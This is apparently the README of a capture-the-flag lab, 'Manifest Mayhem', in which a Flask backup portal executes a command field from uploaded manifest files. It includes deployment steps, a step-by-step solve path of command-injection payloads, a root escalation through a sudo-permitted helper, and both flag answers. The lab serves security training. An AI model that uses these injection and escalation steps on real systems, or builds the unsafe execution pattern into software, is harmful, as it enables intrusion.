# Manifest Mayhem

Manifest Mayhem is a web-based Capture The Flag (CTF) challenge that simulates a real-world supply-chain vulnerability caused by unsafe execution of backup metadata.

## Challenge Description
Participants interact with the "Acme Backup Center," an internal portal used by employees to upload and restore backups.

The vulnerability exists because the application blindly trusts the `decompress` command stored inside a backup manifest file (`manifest.json`) and executes it on the server when the backup is restored. This leads to command injection, allowing players to access the system and eventually escalate their privileges.

## Infrastructure
- **Framework:** Python / Flask
- **Database:** SQLite
- **Architecture:** Single Docker container (Ubuntu 22.04)

## Deployment Instructions

### Prerequisites
- Docker
- Docker Compose

### Building and Running
1. Clone or navigate to the repository directory.
2. Build and start the container using Docker Compose:
   ```bash
   docker-compose up -d --build
   ```
3. The challenge will be accessible at: `http://localhost:5000`

### Stopping the Challenge
```bash
docker-compose down
```

## Intended Solve Path

### Phase 1: Command Injection
1. Create a `manifest.json` with a malicious decompress command. For example:
   ```json
   {
       "database": "db.sql",
       "decompress": "whoami"
   }
   ```
2. Zip the manifest (e.g., `zip backup.zip manifest.json`).
3. Upload `backup.zip` through the web UI and navigate to the "Restore Backup" page.
4. Restore the backup.
5. Check the "Restore Logs" page to view the output (e.g., `builder`).

### Phase 2: Enumeration and User Flag
1. Use the same command injection vulnerability to search for flags:
   ```json
   {
       "decompress": "cat /home/builder/user.txt"
   }
   ```
2. Check the logs to retrieve the User Flag: `ctf{manifest_execution_success}`

### Phase 3: Privilege Escalation
1. Check the sudo permissions for the `builder` user:
   ```json
   {
       "decompress": "sudo -l"
   }
   ```
2. Discover that `builder` can run `/usr/local/bin/restore-helper` as root without a password.

3. Review the `/usr/local/bin/restore-helper` binary to understand how it works (it reads from `/opt/backup-center/config/restore.json`).

### Phase 4: Root Execution
1. Craft the `restore.json` file using command injection:
   ```json
   {
       "decompress": "echo '{\"command\":\"cat /root/root.txt\"}' > /opt/backup-center/config/restore.json"
   }
   ```
2. Execute the helper script via sudo:
   ```json
   {
       "decompress": "sudo /usr/local/bin/restore-helper"
   }
   ```
3. Check the logs to retrieve the Root Flag: `ctf{trusting_metadata_is_dangerous}`

## Security Constraints Note
The challenge uses constraints (timeout of 5 seconds, max output of 50KB) to ensure stability and prevent resource exhaustion.
